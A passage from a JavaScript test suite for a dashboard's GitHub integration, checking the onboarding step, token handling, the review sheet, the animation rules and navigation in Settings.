    T.check("entry: key/eyebrow/title/sub exactly §1.3", /^[a-z][a-z0-9_-]{1,23}$/.test(e.key) &&
      e.eyebrow === "Optional · GitHub" && e.title === "Let Hermes propose code changes on GitHub" &&
      e.sub === "Nothing is pushed until you approve it here, and never to your main branch.");
    T.check("entry: after prefs, optional, every hook function", e.after === "prefs" && e.optional === true &&
      ["render", "wire", "save", "statusRow", "summary"].every(function (k) { return typeof e[k] === "function"; }));
    // (2) loaded AFTER: registerStep is used
    const w2 = await page({ before: function (x) {
      x.__run("window.__reg = []; window.hermesOnboardingSteps = [{key:'github', title:'old'}, {key:'other', title:'x'}];" +
        " window.hermesOnboarding = { registerStep: function (en) { __reg.push(en); } };", "onb-first.js");
    } });
    T.check("loaded second: hermesOnboarding.registerStep(entry) is called once", w2.__reg.length === 1 && w2.__reg[0].key === "github");
    T.check("...and the array is left to the hook", w2.hermesOnboardingSteps.length === 2 && w2.hermesOnboardingSteps[0].title === "old");
    // (3) an older entry with the same key in the array (no hook yet): replaced
    const w3 = await page({ before: function (x) {
      x.__run("window.hermesOnboardingSteps = [{key:'github', title:'old'}, {key:'other', title:'x'}];", "pre.js");
    } });
    T.check("same key already in the array: replaced, not duplicated", w3.hermesOnboardingSteps.length === 2 &&
      w3.hermesOnboardingSteps[0].title === "Let Hermes propose code changes on GitHub" && w3.hermesOnboardingSteps[1].key === "other");
  });

  await scenario("onboarding step: render / wire / skip / save / summary / statusRow", async function () {
    const okPayload = statusOn({ stored: true, checks_passed: { contents_write: "verified", pull_requests: "ok" }, drift: [], attention: [] });
    // the boot read fails, so the step starts with no status of its own
    const w = await page({ routes: { "/api/github/status": { __status: 503, body: { ok: false } }, "/api/github/connect": okPayload,
      "/api/github/ambient": { ok: true, ambient: AMBIENT }, "/api/github/changes": { ok: true, changes: [] } } });
    const e = w.hermesOnboardingSteps[0];
    T.check("statusRow before any read: a neutral, true line", JSON.stringify(e.statusRow({})) ===
      JSON.stringify(["", "GitHub", "Optional. Connect it in Settings › GitHub whenever you like."]));
    w.__routes["/api/github/status"] = statusOff();
    let reps = 0;
    const ctx = { rerun: false, data: { ok: true }, repaint: function () { reps++; }, setErr: function () {} };
    const node = w.document.querySelector("#onb-sheet .onb-body");
    const fetches0 = w.__fetches.length;
    node.innerHTML = e.render(ctx);
    e.wire(node, ctx); await w.__tick(10);
    const t = txt(node);
    const C = G(w).COPY;
    T.check("render: both paragraphs and the numbered list", t.indexOf(C.p1) >= 0 && t.indexOf(C.p2) >= 0 &&
      node.querySelectorAll("ul.ghc-steps li").length === 3);
    T.check("render: the three buttons", /Open GitHub to create the token/.test(t) && /Check token/.test(t) &&
      txt(node.querySelector('button[data-gh="skip"]')).trim() === "Skip — connect later in Settings › GitHub");
    T.check("render: field label, placeholder, helper", !!node.querySelector("#ghstep-token") &&
      node.querySelector("#ghstep-token").getAttribute("placeholder") === "github_pat_…" && /Never shown again/.test(t));
    T.check("render does not repeat the title (the sheet shows eyebrow/title/sub)", t.indexOf(e.title) < 0);
    const after = w.__fetches.slice(fetches0).map(function (f) { return f.url; });
    T.check("wire: its own status read and NOTHING else (no network until Check token)",
      JSON.stringify(after) === JSON.stringify(["/api/github/status?scan=0"]), after);
    T.check("wire never repaints the whole sheet from a fetch", reps === 0);
    T.check("statusRow after the read: not connected", e.statusRow({})[2].indexOf("Not connected.") === 0);
    // Skip advances through the sheet's own primary button
    let goClicks = 0;
    w.document.querySelector("#onb-sheet .onb-go").onclick = function () { goClicks++; };
    w.__click(node.querySelector('button[data-gh="skip"]'));
    T.check("Skip advances (the sheet's Continue)", goClicks === 1);
    // with the real hook the footer has its own Skip (which never calls save()): preferred
    const foot = w.document.createElement("div"); foot.className = "onb-foot";
    const skBtn = w.document.createElement("button"); skBtn.setAttribute("data-act", "skip");
    let skClicks = 0; skBtn.onclick = function () { skClicks++; };
    foot.appendChild(skBtn); w.document.getElementById("onb-sheet").appendChild(foot);
    w.__click(node.querySelector('button[data-gh="skip"]'));
    T.check("Skip uses the hook's own footer Skip when it is there (not Continue)", skClicks === 1 && goClicks === 1);
    T.check("save() after Skip resolves {}", JSON.stringify(await e.save(ctx)) === "{}");
    T.check("summary after Skip: not connected, later in Settings", /^GitHub: not connected\. You can connect it any time/.test(e.summary(ctx)[0]));
    // a pasted, unchecked token at save: cleared, never kept
    node.querySelector("#ghstep-token").value = TOKEN;
    T.check("save() with an unchecked token resolves {}", JSON.stringify(await e.save(ctx)) === "{}");
    T.check("...the field is emptied, the token sent nowhere", node.querySelector("#ghstep-token").value === "" &&
      calls(w, "/api/github/connect").length === 0 && everything(w).indexOf(TOKEN) < 0);
    T.check("...and the Ready summary says so", /was not checked, and Hermes did not keep it/.test(e.summary(ctx)[0]));
    // Check token in the step
    node.querySelector("#ghstep-token").value = TOKEN;
    w.__click(node.querySelector('button[data-gh="check"]')); await w.__tick(14);
    T.check("Check token in the step: the same POST", bodies(w, "/api/github/connect").length === 1 &&
      bodies(w, "/api/github/connect")[0].token === TOKEN);
    T.check("...the success panel replaces the form in place", /Connected as @octo-owner\./.test(txt(node)) &&
      !node.querySelector("input[data-gh-token]"));
    T.check("...with other GitHub access read locally", /GitHub CLI/.test(txt(node)));
    T.check("save() -> {applied:['GitHub connected as @login']}", JSON.stringify(await e.save(ctx)) ===
      JSON.stringify({ applied: ["GitHub connected as @octo-owner"] }));
    // the same line as applied (the sheet drops the duplicate after Continue);
    // the footer's Skip never calls save(), so summary() must carry it too
    T.check("summary repeats the connected line (Skip never calls save())",
      JSON.stringify(e.summary(ctx)) === JSON.stringify(["GitHub connected as @octo-owner"]), e.summary(ctx));
    T.check("statusRow: connected", JSON.stringify(e.statusRow({}).slice(0, 2)) === JSON.stringify(["ok", "GitHub"]) &&
      /Connected as @octo-owner/.test(e.statusRow({})[2]));
    T.check("the token is nowhere after the step", everything(w).indexOf(TOKEN) < 0);
    T.check("no data-act in the step markup (the sheet's own namespace)", !/data-act=/.test(html(node)));

    // already connected before the sheet opened
    const w2 = await page({ routes: { "/api/github/status": statusOn() } });
    const e2 = w2.hermesOnboardingSteps[0];
    const n2 = w2.document.querySelector("#onb-sheet .onb-body");
    n2.innerHTML = e2.render(ctx); e2.wire(n2, ctx); await w2.__tick(10);
    T.check("already connected: the step says so and offers no form", /already connected as @octo-owner/.test(txt(n2)) &&
      !n2.querySelector("input[data-gh-token]"));
    T.check("...summary: unchanged", /already connected as @octo-owner — unchanged/.test(e2.summary(ctx)[0]));
    T.check("...save() resolves {}", JSON.stringify(await e2.save(ctx)) === "{}");
  });

  // =========================================================================
  await scenario("motion: only through HermesAnim; instant when reduced", async function () {
    let L = null;
    const w = await page({ routes: { "/api/github/status": statusOn({ pending: 1, drift: [], attention: [] }),
      "/api/github/changes": function (url) { return url.indexOf("?id=") > 0 ? { ok: true, change: change(ID1) } :
        { ok: true, changes: [summary(ID2)] }; }, "/api/github/ambient": { ok: true, ambient: AMBIENT }, "/api/access": { dirs: [] } },
      before: function (x) { L = AS.install(x, {}); x.__run(ANIM, "aux_anim.js"); } });
    await mountCard(w);
    const m0 = L.of("motion", "animate").length;
    G(w).paintCard(false);
    G(w).state.lastPollAt = Date.now() - 61000;
    await G(w).poll(false); await w.__tick(8);
    T.check("a card repaint and a poll animate nothing", L.of("motion", "animate").length === m0);
    await G(w).openReview(ID1); await w.__tick(10);
    const s = sheet(w);
    const opens = L.of("motion", "animate").filter(function (c) { return c.el === s; });
    T.check("opening the sheet is one HermesAnim enter on the sheet (opacity only)", opens.length === 1 &&
      Object.keys(opens[0].kf).join() === "opacity");
    L.finishAll();
    G(w).closeReview();
    const exits = L.of("motion", "animate").filter(function (c) { return c.el === s; });
    T.check("closing is an exit on the sheet (opacity only)", exits.length === 2 && Object.keys(exits[1].kf).join() === "opacity");
    T.check("...the sheet hides only when the exit ends", s.hidden === false);
    L.finishAll(); await w.__tick(4);
    T.check("...then it is hidden", s.hidden === true);
    T.check("nothing in <header> was animated", !L.of("motion", "animate").some(function (c) { return c.el.closest && c.el.closest("header"); }));
    // reopen during the exit: the sheet stays open
    await G(w).openReview(ID1); await w.__tick(8);
    G(w).closeReview();
    await G(w).openReview(ID1); await w.__tick(8);
    L.finishAll(); await w.__tick(4);
    T.check("reopening during the exit keeps the sheet open (the exit's done never hides it)", sheet(w).hidden === false);

    // reduced motion (the in-app switch): instant
    let L2 = null;
    const w2 = await page({ routes: { "/api/github/status": statusOff(), "/api/github/changes": { ok: true, change: change(ID1) } },
      before: function (x) { x.document.documentElement.setAttribute("data-reduce", "1"); L2 = AS.install(x, {}); x.__run(ANIM, "aux_anim.js"); } });
    await G(w2).openReview(ID1); await w2.__tick(10);
    G(w2).closeReview();
    T.check("reduced: no animation at all, the sheet hides at once", L2.of("motion", "animate").length === 0 && sheet(w2).hidden === true);
    // OS reduced motion
    let L3 = null;
    const w3 = await page({ media: function (q) { return /prefers-reduced-motion/.test(q); },
      routes: { "/api/github/status": statusOff(), "/api/github/changes": { ok: true, change: change(ID1) } },
      before: function (x) { L3 = AS.install(x, {}); x.__run(ANIM, "aux_anim.js"); } });
    await G(w3).openReview(ID1); await w3.__tick(10);
    G(w3).closeReview();
    T.check("OS reduced motion: instant too", L3.of("motion", "animate").length === 0 && sheet(w3).hidden === true);
  });

  // =========================================================================
  await scenario("on the real index.html with the real Settings shell", async function () {
    // browser named access makes #toast shadow index.html's toast() in the
    // mini DOM (a browser lets the function win): t_anim_hub's workaround
    const w = await bootDashboard({ aux: ["aux_settings_shell.js", "aux_github.js"],
      before: function (w0) { delete w0.toast; }, routes: {
      "/api/github/status": statusOn({ pending: 1, drift: [], attention: [] }),
      "/api/github/ambient": { ok: true, ambient: AMBIENT }, "/api/access": { dirs: [] },
      "/api/github/changes": function (url) {
        if (url.indexOf("?id=") > 0) return { ok: true, change: change(url.split("?id=")[1]) };
        return { ok: true, pending: 1, changes: [summary(ID1)] };
      } } });
    const d = w.document;
    w.__run("setView('mind')");
    await w.__run("mindExtras()"); await w.__tick(14);
    const c = d.getElementById("mind-extra-github");
    T.check("mounted in the real Settings › GitHub panel", !!c && !!c.closest("#sec-github"));
    T.check("...not left directly under #view-mind", c && c.parentNode.id !== "view-mind");
    T.check("index.html's esc() and HA() are what it uses (no page error)", w.__errors.filter(function (e) {
      return /aux_github/.test(String(e && e.stack)); }).length === 0, w.__errors.map(String).slice(0, 3));
    // Connections keeps one quiet line, and every old way in still arrives
    const quiet = d.getElementById("set-gh-line");
    T.check("Connections keeps one line: the state in words and a button, no form and no switch", !!quiet && !!quiet.closest("#sec-connections") &&
      /Connected as @octo-owner · 1 change waiting for your review/.test(txt(quiet)) && quiet.querySelectorAll("button").length === 1 && !quiet.querySelector("input,textarea"), txt(quiet));
    const shown = function () { return Array.from(d.querySelectorAll("#set-panels>.set-panel")).filter(function (p) { return !p.hidden; }).map(function (p) { return p.id; }).join(); };
    const from = async function (go) { w.settingsShow("overview"); w.__flushTimers(2); await w.__tick(4); await go(); await w.__tick(10); return shown(); };
    const ways = {
      "the line's button": await from(function () { w.settingsShow("connections"); w.__click(quiet.querySelector("[data-gh-go]")); }),
      "settingsShow(connections, card)": await from(function () { w.settingsShow("connections", "mind-extra-github"); }),
      "the old address": await from(function () { w.location.hash = "#settings/connections@mind-extra-github"; w.dispatchEvent(new Event("hashchange")); }),
      "the new address": await from(function () { w.location.hash = "#settings/github"; w.dispatchEvent(new Event("hashchange")); }),
      "the settings search": await from(function () { const q = d.getElementById("set-search"); q.focus(); q.value = "github";
        q.dispatchEvent(new Event("input", { bubbles: true })); w.__key(q, "Enter"); })
    };
    T.check("every link that led to the card opens its new page", Object.keys(ways).every(function (k) { return ways[k] === "sec-github"; }), ways);
    const find = function (q) { const f = d.getElementById("set-search"); w.settingsShow("overview"); f.focus(); f.value = q; f.dispatchEvent(new Event("input", { bubbles: true }));
      const t = Array.from(d.querySelectorAll("#set-hits .set-hit .h-t")).map(txt); f.value = ""; f.dispatchEvent(new Event("input", { bubbles: true })); return t; };
    const first = ["waiting", "recent pushes", "repositories", "disconnect", "revoke", "update key", "pause gi"].map(function (q) { return find(q)[0]; });
    T.check("the settings search finds every part of the page by its own name", first.join("|") === "Waiting for your review|Recent pushes|Repositories|Disconnect or revoke the key|Disconnect or revoke the key|Update key|Pause GitHub writes", first);
    // decided in the sheet: the line counts what the page counts, before any poll
    w.__routes["/api/github/changes"] = function (url) {
      return url.indexOf("?id=") > 0 ? { ok: true, change: change(ID1) } : { ok: true, pending: 0, changes: [summary(ID1, { state: "rejected" })] };
    };
    w.__routes["/api/github/changes/decide"] = { ok: true, id: ID1, state: "rejected" };
    await w.hermesGitHub.openReview(ID1); await w.__tick(6);
    const no = d.querySelector('#gh-review [data-ghr="reject"]'); if (no) w.__click(no); await w.__tick(12);
    w.hermesGitHub.closeReview(); await w.__tick(4);
    T.check("a change decided a moment ago is not still waiting in Connections", calls(w, "/api/github/changes/decide").length === 1 && txt(quiet).indexOf("waiting") < 0, txt(quiet));
    const rail = Array.from(d.querySelectorAll("#set-rail .set-item")).map(function (r) { return r.getAttribute("data-sec"); });
    T.check("the page stands right after Connections in the list of 14", rail.length === 14 && rail[rail.indexOf("sec-connections") + 1] === "sec-github", rail);
    // a new change -> index.html's real toast(), and a click opens the review
    w.__routes["/api/github/changes"] = function (url) {
      if (url.indexOf("?id=") > 0) return { ok: true, change: change(url.split("?id=")[1]) };
      return { ok: true, pending: 2, changes: [summary(ID1), summary(ID2)] };
    };
    w.__routes["/api/github/status"] = statusOn({ pending: 2, drift: [], attention: [] });
    w.hermesGitHub.state.lastPollAt = Date.now() - 61000;
    await w.hermesGitHub.poll(false); await w.__tick(8);
    const t = d.getElementById("toast");
    T.check("the real toast() shows 'Hermes has a GitHub change for you'", t.textContent === "Hermes has a GitHub change for you" &&
      t.classList.contains("on"));
    w.__click(t); await w.__tick(12);
    const s = d.getElementById("gh-review");
    T.check("clicking it opens the review sheet over the page", !!s && !s.hidden && /Fix/.test(s.textContent));
    w.__key(d.activeElement, "Escape"); await w.__tick(4);
    T.check("Esc closes it (the page's own Esc handler stays out of it)", s.hidden === true);
    const show = w.settingsShow, asked = [];
    w.settingsShow = function (sec, row) { asked.push([sec, row]); return show.apply(this, arguments); };
    const opened = await w.hermesGitHub.openCard();
    w.settingsShow = show;
    T.check("openCard() asks the Settings shell for the card itself, so the scroll is held while cards mount",
      asked.length === 1 && asked[0][0] === "github" && asked[0][1] === "mind-extra-github", asked);
    T.check("openCard() shows Settings › GitHub with the card", opened === true && !d.getElementById("view-mind").hidden &&
      !d.getElementById("sec-github").hidden);
  });

  T.done();
})();
